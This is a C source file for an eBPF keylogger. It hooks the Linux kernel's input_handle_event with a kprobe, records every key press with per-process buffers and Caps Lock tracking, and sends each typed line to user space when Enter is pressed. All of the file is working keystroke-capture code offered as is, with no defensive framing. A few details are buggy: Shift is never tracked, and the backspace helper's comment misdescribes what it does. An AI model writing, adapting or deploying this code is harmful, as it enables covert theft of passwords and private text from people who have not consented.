#include <linux/bpf.h>
#include <linux/ptrace.h>
#include <linux/input.h>
#include <linux/keyboard.h>
#include <linux/kernel.h>
#include <linux/sched.h>
#include <linux/types.h>
#include <bpf/bpf_helpers.h>
#include <bpf/bpf_tracing.h>

#include "keylogger.h"

typedef __u32 u32;

char LICENSE[] SEC("license") = "Dual BSD/GPL"; // License declaration for eBPF programs

// Structure representing a circular buffer
struct msg_buffer {
    char msg[MAX_MSG_SIZE];     // Array to store typed characters
    unsigned int head;          // Index for writing new characters
    unsigned int tail;          // Index for reading the oldest character
};

// Hash map to store a message buffer for each process
struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, u32);
    __type(value, struct msg_buffer);
} msg_buffers SEC(".maps");

// Hash map to store the Caps Lock state per process
struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, u32);
    __type(value, int);
} capslock_state SEC(".maps");

// Hash map to store the Shift key state per process
struct {
    __uint(type, BPF_MAP_TYPE_HASH);
    __uint(max_entries, 1024);
    __type(key, u32);
    __type(value, int);
} shift_state SEC(".maps");

// Perf event map to send data to user space
struct {
    __uint(type, BPF_MAP_TYPE_PERF_EVENT_ARRAY);
    __uint(key_size, sizeof(u32));
    __uint(value_size, sizeof(u32));
} events SEC(".maps");

// Initializes the message buffer
void init_buffer(struct msg_buffer *msg_buf) {
    msg_buf->head = 0;
    msg_buf->tail = 0;
}

// Adds a character to the circular buffer
void add_to_buffer(struct msg_buffer *msg_buf, char key) {
    if (msg_buf->head < MAX_MSG_SIZE) {
        msg_buf->msg[msg_buf->head] = key;
        msg_buf->head = (msg_buf->head + 1) % MAX_MSG_SIZE;

        // If the buffer is full, advance the tail to overwrite the oldest character
        if (msg_buf->head == msg_buf->tail) {
            msg_buf->tail = (msg_buf->tail + 1) % MAX_MSG_SIZE;
        }
    }
}

// Removes the oldest character from the buffer
void remove_from_buffer(struct msg_buffer *msg_buf) {
    if (msg_buf->tail != msg_buf->head) {
        msg_buf->head = (msg_buf->head - 1) % MAX_MSG_SIZE;
    }
}

// Reads a character from the buffer at the given index (or at tail if index == -1)
char read_from_buffer(struct msg_buffer *msg_buf, int index) {
    if (index == -1) {
        index = msg_buf->tail;
    }
    if (index < 0 || index >= MAX_MSG_SIZE) {
        return -1; // Invalid index
    }
    if (msg_buf->tail == msg_buf->head) {
        return -1; // Buffer is empty
    }
    return msg_buf->msg[index];
}

// Clears the buffer by reinitializing it
void clear_buffer(struct msg_buffer *msg_buf) {
    init_buffer(msg_buf);
}

// Sends the content of the buffer to user space via a perf event
static __inline void display_buffer(struct pt_regs *ctx, struct msg_buffer *msg_buf, u32 pid) {
    struct log_event event = {};
    event.pid = pid;

    unsigned int i = msg_buf->tail;
    unsigned int j = 0;

    // Copy characters from buffer into the log_event
    while (i != msg_buf->head && j < MAX_MSG_SIZE - 1) {
        char c = read_from_buffer(msg_buf, i);
        event.msg[j++] = c;
        i = (i + 1) % MAX_MSG_SIZE;
    }

    event.msg[j] = '\0'; // Null-terminate the string

    // Send the event to user space
    bpf_perf_event_output(ctx, &events, BPF_F_CURRENT_CPU, &event, sizeof(event));
}

// Translates a Linux key code to its ASCII character, considering case
static char translate_linux_key_code(unsigned int code, int is_uppercase) {
    bpf_printk("Translating key code: %d, uppercase: %d\n", code, is_uppercase);

    #pragma unroll 50
    for (int i = 0; i < 50; i++) {
        if (i >= sizeof(key_map) / sizeof(key_map[0])) {
            break;
        }

        if (key_map[i].code == code){
            char result = is_uppercase ? key_map[i].shifted : key_map[i].normal;
            bpf_printk("Translated found %c\n", result);
            return result;
        }
    }

    bpf_printk("No translation found for key: %d\n", code);
    return 0; // Return 0 if no match found
}

// Handles key events based on the key code (e.g., special keys like backspace, tab, etc.)
static __always_inline int handle_key_event(struct pt_regs *ctx, struct msg_buffer *msg_buf, int key, int *capslock, int *shift) {
    int is_uppercase = (*capslock || *shift);
    char c = 0;

    bpf_printk("Processing key: %d\n", key);

    switch (key) {
        case KEY_BACKSPACE:
            remove_from_buffer(msg_buf); // Remove last character
            break;
        case KEY_TAB:
            clear_buffer(msg_buf); // Clear entire buffer
            break;
        case KEY_ENTER:
            display_buffer(ctx, msg_buf, bpf_get_current_pid_tgid() >> 32); // Send buffer to user space
            break;
        case KEY_CAPSLOCK:
            *capslock = !*capslock; // Toggle Caps Lock state
            break;
        default:
            c = translate_linux_key_code(key, is_uppercase);
            if (c != 0) {
                add_to_buffer(msg_buf, c); // Add translated char to buffer
            }
            break;
    }

    return 0;
}

// Processes a keypress for the given process (initializes state and handles the key)
static __always_inline int process_keypress(struct pt_regs *ctx, u32 pid, unsigned int code) {
    // Get or initialize message buffer
    struct msg_buffer *buf = bpf_map_lookup_elem(&msg_buffers, &pid);
    if (!buf) {
        struct msg_buffer new_buf = {};
        bpf_map_update_elem(&msg_buffers, &pid, &new_buf, BPF_ANY);
        buf = bpf_map_lookup_elem(&msg_buffers, &pid);
        if (!buf)
            return 0;
    }

    // Get or initialize capslock state
    int zero = 0;
    int *caps = bpf_map_lookup_elem(&capslock_state, &pid);
    if (!caps) {
        bpf_map_update_elem(&capslock_state, &pid, &zero, BPF_ANY);
        caps = bpf_map_lookup_elem(&capslock_state, &pid);
    }

    // Get or initialize shift state
    int *shift = bpf_map_lookup_elem(&shift_state, &pid);
    if (!shift) {
        bpf_map_update_elem(&shift_state, &pid, &zero, BPF_ANY);
        shift = bpf_map_lookup_elem(&shift_state, &pid);
    }

    // Handle the key event
    if (caps && shift && buf) {
        handle_key_event(ctx, buf, code, caps, shift);
    }

    return 0;
}

// Entry point: probes the input_handle_event kernel function
SEC("kprobe/input_handle_event")
int wait_for_key_event(struct pt_regs *ctx) {
    u32 pid = bpf_get_current_pid_tgid() >> 32;

    // Get arguments of input_handle_event
    unsigned int type = (unsigned int)PT_REGS_PARM2(ctx);
    unsigned int code = (unsigned int)PT_REGS_PARM3(ctx);
    int value = (int)PT_REGS_PARM4(ctx);

    // Only process key press events (EV_KEY with value == 1)
    if (type != EV_KEY || value != 1) {
        return 0;
    }

    // Delegate to helper function
    return process_keypress(ctx, pid, code);
}
